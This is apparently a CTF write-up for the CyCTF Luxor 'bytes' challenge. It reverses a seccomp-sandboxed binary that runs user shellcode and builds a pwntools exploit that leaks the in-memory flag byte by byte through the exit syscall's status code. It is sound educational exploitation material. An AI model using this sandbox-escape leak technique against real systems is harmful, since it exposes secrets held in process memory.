---
title: "bytes pwn challenge from CyCTF Luxor: leaking memory with the exit syscall"
description: "The seccomp sandbox kills every normal way to print the flag, so we leak it one byte at a time through the exit code."
tags: [pwn, binary-exploitation, reverse-engineering, ctf]
cover: /assets/img/cyctf-luxor/cover.png
medium: https://k45w4ra.medium.com/bytes-pwn-challenge-from-cyctf-luxor-how-to-make-exit-syscall-leak-from-memory-deaa3b4d701e
---
If you want to try the challenge yourself first, you can download it here: [k45w4ra/bytes-challenge](https://github.com/k45w4ra/bytes-challenge).

<details class="toc" markdown="1">
<summary>Contents</summary>

* toc
{:toc}

</details>

## Analysis

First I ran `checksec` to see the mitigations on the binary:

```text
[*] '/home/ahmed/file/ctfs/cyctf luxor/bytes/app-bytes'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

The binary has Partial RELRO and a stack canary, but no NX and no PIE. The stack is executable, so the challenge wants shellcode from us. I started reversing it to decide on an approach.

This is `main`, decompiled with Ghidra:

```c
void main(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
         undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8)

{
  int iVar1;
  undefined8 in_RCX;
  undefined8 extraout_RDX;
  mbstate_t in_R8;
  undefined8 in_R9;
  undefined8 uVar2;
  int local_c;

  setup();
  load_flag();
  banner();
  while( true ) {
    while( true ) {
      uVar2 = menu();
      iVar1 = __isoc99_scanf(uVar2,param_2,param_3,param_4,param_5,param_6,param_7,param_8,
                             (mbstate_t)0x4a10fc,&local_c,extraout_RDX,in_RCX,in_R8,in_R9);
      if (iVar1 != 1) {
        puts("Invalid input!");
                    /* WARNING: Subroutine does not return */
        exit(1);
      }
      getchar();
      if (local_c != 1) break;
      run_code();
    }
    if (local_c == 2) break;
    puts("Invalid choice!");
  }
  puts("Goodbye!");
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```

It calls `load_flag`, then prints a menu and reads our choice. Choice 1 runs a function called `run_code`, which takes shellcode from us, copies it into memory and runs it. Choice 2 exits.

```c
void load_flag(void)

{
  int __fd;

  __fd = open("./flag.txt",0);
  if (__fd < 0) {
    perror("flag");
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  memset(flag,0,0x80);
  read(__fd,flag,0x7f);
  close(__fd);
  return;
}
```

`load_flag` reads the flag into memory. So the flag is already in the process, and we need to leak it, or write shellcode that prints it from memory.

<details markdown="1">
<summary>Decompiled run_code (234 lines)</summary>

```c
void run_code(void)

{
  ssize_t sVar1;
  undefined2 local_1f8;
  undefined1 local_1f6;
  undefined1 local_1f5;
  undefined4 local_1f4;
  undefined2 local_1f0;
  undefined1 local_1ee;
  undefined1 local_1ed;
  undefined4 local_1ec;
  undefined2 local_1e8;
  undefined1 local_1e6;
  undefined1 local_1e5;
  undefined4 local_1e4;
  undefined2 local_1e0;
  undefined1 local_1de;
  undefined1 local_1dd;
  undefined4 local_1dc;
  undefined2 local_1d8;
  undefined1 local_1d6;
  undefined1 local_1d5;
  undefined4 local_1d4;
  undefined2 local_1d0;
  undefined1 local_1ce;
  undefined1 local_1cd;
  undefined4 local_1cc;
  undefined2 local_1c8;
  undefined1 local_1c6;
  undefined1 local_1c5;
  undefined4 local_1c4;
  undefined2 local_1c0;
  undefined1 local_1be;
  undefined1 local_1bd;
  undefined4 local_1bc;
  undefined2 local_1b8;
  undefined1 local_1b6;
  undefined1 local_1b5;
  undefined4 local_1b4;
  undefined2 local_1b0;
  undefined1 local_1ae;
  undefined1 local_1ad;
  undefined4 local_1ac;
  undefined2 local_1a8;
  undefined1 local_1a6;
  undefined1 local_1a5;
  undefined4 local_1a4;
  undefined2 local_1a0;
  undefined1 local_19e;
  undefined1 local_19d;
  undefined4 local_19c;
  undefined2 local_198;
  undefined1 local_196;
  undefined1 local_195;
  undefined4 local_194;
  undefined2 local_190;
  undefined1 local_18e;
  undefined1 local_18d;
  undefined4 local_18c;
  undefined2 local_188;
  undefined1 local_186;
  undefined1 local_185;
  undefined4 local_184;
  undefined2 local_180;
  undefined1 local_17e;
  undefined1 local_17d;
  undefined4 local_17c;
  undefined2 local_178;
  undefined1 local_176;
  undefined1 local_175;
  undefined4 local_174;
  undefined2 local_170;
  undefined1 local_16e;
  undefined1 local_16d;
  undefined4 local_16c;
  undefined2 local_168;
  undefined1 local_166;
  undefined1 local_165;
  undefined4 local_164;
  undefined2 local_160;
  undefined1 local_15e;
  undefined1 local_15d;
  undefined4 local_15c;
  undefined2 local_158;
  undefined1 local_156;
  undefined1 local_155;
  undefined4 local_154;
  undefined2 local_150;
  undefined1 local_14e;
  undefined1 local_14d;
  undefined4 local_14c;
  undefined2 local_148 [4];
  undefined2 *local_140;
  uint local_12c;
  undefined1 local_128 [256];
  code *local_28;
  code *local_20;
  uint local_14;
  __pid_t local_10;
  int local_c;

  printf("Enter your shellcode (max 256 bytes): ");
  sVar1 = read(0,local_128,0x100);
  local_c = (int)sVar1;
  if (local_c < 1) {
    puts("Invalid input!");
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  local_10 = fork();
  if (local_10 < 0) {
    perror("fork");
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  if (local_10 != 0) {
    waitpid(local_10,(int *)&local_12c,0);
    if ((local_12c & 0x7f) == 0) {
      local_14 = (int)local_12c >> 8 & 0xff;
      printf("Shellcode exited with code: %d\n",local_14);
    }
    else if ('\0' < (char)(((byte)local_12c & 0x7f) + 1) >> 1) {
      printf("Shellcode terminated by signal: %d\n",local_12c & 0x7f);
    }
    return;
  }
  close(0);
  close(1);
  close(2);
  local_1f8 = 0x20;
  local_1f6 = 0;
  local_1f5 = 0;
  local_1f4 = 0;
  local_1f0 = 0x15;
  local_1ee = 0;
  local_1ed = 1;
  local_1ec = 0x3c;
  local_1e8 = 6;
  local_1e6 = 0;
  local_1e5 = 0;
  local_1e4 = 0x7fff0000;
  local_1e0 = 0x15;
  local_1de = 0;
  local_1dd = 1;
  local_1dc = 0xe7;
  local_1d8 = 6;
  local_1d6 = 0;
  local_1d5 = 0;
  local_1d4 = 0x7fff0000;
  local_1d0 = 0x15;
  local_1ce = 0;
  local_1cd = 1;
  local_1cc = 2;
  local_1c8 = 6;
  local_1c6 = 0;
  local_1c5 = 0;
  local_1c4 = 0;
  local_1c0 = 0x15;
  local_1be = 0;
  local_1bd = 1;
  local_1bc = 0x101;
  local_1b8 = 6;
  local_1b6 = 0;
  local_1b5 = 0;
  local_1b4 = 0;
  local_1b0 = 0x15;
  local_1ae = 0;
  local_1ad = 1;
  local_1ac = 0x3b;
  local_1a8 = 6;
  local_1a6 = 0;
  local_1a5 = 0;
  local_1a4 = 0;
  local_1a0 = 0x15;
  local_19e = 0;
  local_19d = 1;
  local_19c = 0x142;
  local_198 = 6;
  local_196 = 0;
  local_195 = 0;
  local_194 = 0;
  local_190 = 0x15;
  local_18e = 0;
  local_18d = 1;
  local_18c = 1;
  local_188 = 6;
  local_186 = 0;
  local_185 = 0;
  local_184 = 0;
  local_180 = 0x15;
  local_17e = 0;
  local_17d = 1;
  local_17c = 0x14;
  local_178 = 6;
  local_176 = 0;
  local_175 = 0;
  local_174 = 0;
  local_170 = 0x15;
  local_16e = 0;
  local_16d = 1;
  local_16c = 0x2c;
  local_168 = 6;
  local_166 = 0;
  local_165 = 0;
  local_164 = 0;
  local_160 = 0x15;
  local_15e = 0;
  local_15d = 1;
  local_15c = 0x2e;
  local_158 = 6;
  local_156 = 0;
  local_155 = 0;
  local_154 = 0;
  local_150 = 6;
  local_14e = 0;
  local_14d = 0;
  local_14c = 0x7fff0000;
  local_148[0] = 0x16;
  local_140 = &local_1f8;
  prctl(0x26,1,0,0,0);
  prctl(0x16,2,local_148);
  local_20 = mmap64((void *)0x0,0x1000,7,0x22,-1,0);
  if (local_20 == (code *)0xffffffffffffffff) {
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  memcpy(local_20,local_128,(long)local_c);
  local_28 = local_20;
  (*local_20)();
  munmap(local_20,0x1000);
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```

</details>

The most important part of `run_code` is this block:

```c
if ((local_12c & 0x7f) == 0) {
      local_14 = (int)local_12c >> 8 & 0xff;
      printf("Shellcode exited with code: %d\n",local_14);
    }
    else if ('\0' < (char)(((byte)local_12c & 0x7f) + 1) >> 1) {
      printf("Shellcode terminated by signal: %d\n",local_12c & 0x7f);
    }
```

The first branch takes the exit code of our shellcode and prints it. The second branch tells us the shellcode was terminated by a signal, and prints the signal number. That, plus the `prctl` calls, suggests a sandbox, so I used `seccomp-tools` to check:

```text
➜  bytes seccomp-tools dump ./app-bytes
=== Byte Organizer v1.0 ===
Welcome! Organize your bytes safely.

1. Run code
2. Exit
> 1
Enter your shellcode (max 256 bytes): 123
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x15 0x00 0x01 0x0000003c  if (A != exit) goto 0003
 0002: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0003: 0x15 0x00 0x01 0x000000e7  if (A != exit_group) goto 0005
 0004: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0005: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0007
 0006: 0x06 0x00 0x00 0x00000000  return KILL
 0007: 0x15 0x00 0x01 0x00000101  if (A != openat) goto 0009
 0008: 0x06 0x00 0x00 0x00000000  return KILL
 0009: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0011
 0010: 0x06 0x00 0x00 0x00000000  return KILL
 0011: 0x15 0x00 0x01 0x00000142  if (A != execveat) goto 0013
 0012: 0x06 0x00 0x00 0x00000000  return KILL
 0013: 0x15 0x00 0x01 0x00000001  if (A != write) goto 0015
 0014: 0x06 0x00 0x00 0x00000000  return KILL
 0015: 0x15 0x00 0x01 0x00000014  if (A != writev) goto 0017
 0016: 0x06 0x00 0x00 0x00000000  return KILL
 0017: 0x15 0x00 0x01 0x0000002c  if (A != sendto) goto 0019
 0018: 0x06 0x00 0x00 0x00000000  return KILL
 0019: 0x15 0x00 0x01 0x0000002e  if (A != sendmsg) goto 0021
 0020: 0x06 0x00 0x00 0x00000000  return KILL
 0021: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

We are in a sandbox. The filter kills the usual ways to open or print the flag (`open`, `openat`, `execve`, `execveat`, `write`, `writev`, `sendto` and `sendmsg`), and `run_code` closes stdin, stdout and stderr before our shellcode runs. What we clearly can use is `exit` and `exit_group`. So I started searching for a way to dump data from memory with only those.

I found this Stack Overflow question: [ARM inline asm: exit system call with value read from memory](https://stackoverflow.com/questions/37358451/arm-inline-asm-exit-system-call-with-value-read-from-memory). It is about an error in someone's ARM assembly, and the answer has the fixed code.

From it I realized that I control the first argument of `exit` (`rdi`), so I can load a value from the flag's address into it. But how does that leak the flag? The program prints the exit code for us:

```c
printf("Shellcode exited with code: %d\n",local_14);
```

To check that I can control the exit code, I tried a fixed value in `rdi`:

```python
shellcode = f"""
    mov rax, 60
    mov rdi, 115
    syscall
    """
```

And it returned:

```text
> Enter your shellcode (max 256 bytes): Shellcode exited with code: 115
```

It works. Now let's give it the address of the flag and try to dump it.

## Exploit

First, find the flag in memory:

```text
pwndbg> r
pwndbg> search "CyCTF{"
Searching for byte: b'CyCTF{'
app-bytes       0x4d1180 'CyCTF{1234567890qwertyuiopasdfghjklzxc}\n'
pwndbg>
```

The flag is at `0x4d1180`, so I built this shellcode:

```python
shellcode = f"""
    mov rax, 60
    mov rdi, [0x4d1180]
    syscall
    """
```

And the output:

```text
> Enter your shellcode (max 256 bytes): Shellcode exited with code: 67
```

Some people will be confused about why the exit code is 67.

![The "67" meme: a shouting boy in a crowd](/assets/img/cyctf-luxor/67.jpg){: width="768" height="432"}
*67*

If you look up exit code 67, you may find this:

```text
67 - An attempt to write on a pipe with no one to read it
```

But we don't write anything. The answer is in the same `printf`: it prints the exit code with `%d`, so we get the byte in decimal and have to convert it to ASCII. 67 is `C`, the first character of our flag.

The exit code only carries one byte, so I run the shellcode once per character:

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./app-bytes_patched")

context.binary = exe


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("addr", 1337)

    return r


def main():
    leak = b""
    for i in range(0x00, 0x30):
        r = conn()
        shellcode = f"""
            mov rax, 60
            mov rdi, [{0x4d1180 + i}]
            syscall
            """
        r.sendline(b"1")
        r.sendline(asm(shellcode))
        r.recvuntil("Shellcode exited with code: ")
        leak += r.recvline()
    print(leak)
    # good luck pwning :)

    r.interactive()


if __name__ == "__main__":
    main()
```

The problem is that it prints the flag like this:

```text
b'67\n121\n67\n84\n70\n123\n49\n50\n51\n52\n53\n54\n55\n56\n57\n48\n113\n119\n101\n114\n116\n121\n117\n105\n111\n112\n97\n115\n100\n102\n103\n104\n106\n107\n108\n122\n120\n99\n125\n10\n0\n0\n0\n0\n0\n0\n0\n0\n'
```

So I replaced each `\n` with a space ([how to do that in Python](https://stackoverflow.com/questions/38642197/use-string-replace-in-a-python-for-loop)):

```python
filtered_leak = leak.replace(b"\n", b" ")
```

And the output was:

```text
b'67 121 67 84 70 123 49 50 51 52 53 54 55 56 57 48 113 119 101 114 116 121 117 105 111 112 97 115 100 102 103 104 106 107 108 122 120 99 125 10 0 0 0 0 0 0 0 0 '
```

Now we need to turn these numbers into ASCII. After more searching I found [this answer](https://stackoverflow.com/questions/4387138/pythonascii-character-decimal-representation-conversion), and added this code:

```python
filtered_leak = leak.replace(b"\n", b" ").split()
flag = ""
for i in filtered_leak:
    flag += chr(int(i))
```

It replaces each `\n` with a space, splits the result, then converts every item to an int and the int to a character. That gives us the flag:

```text
[*] Stopped process '/home/ahmed/file/ctfs/cyctf luxor/bytes/app-bytes_patched' (pid 25660)
CyCTF{1234567890qwertyuiopasdfghjklzxc}
\x00\x00\x00\x00\x00\x00\x00\x00
[*] Switching to interactive mode
[*] Got EOF while reading in interactive
$
```

## Full exploit

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./app-bytes_patched")

context.binary = exe


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("addr", 1337)

    return r


def main():
    leak = b""
    filterd_leak = b""
    for i in range(0x00, 0x30):
        r = conn()
        shellcode = f"""
            mov rax, 60
            mov rdi, [{0x4d1180 + i}]
            syscall
            """
        r.sendline(b"1")
        r.sendline(asm(shellcode))
        r.recvuntil("Shellcode exited with code: ")
        leak += r.recvline()
        r.clean()
        r.close()
    filtered_leak = leak.replace(b"\n", b" ").split()
    flag = ""
    for i in filtered_leak:
        flag += chr(int(i))
    print(flag)
    # good luck pwning :)

    r.interactive()


if __name__ == "__main__":
    main()
```
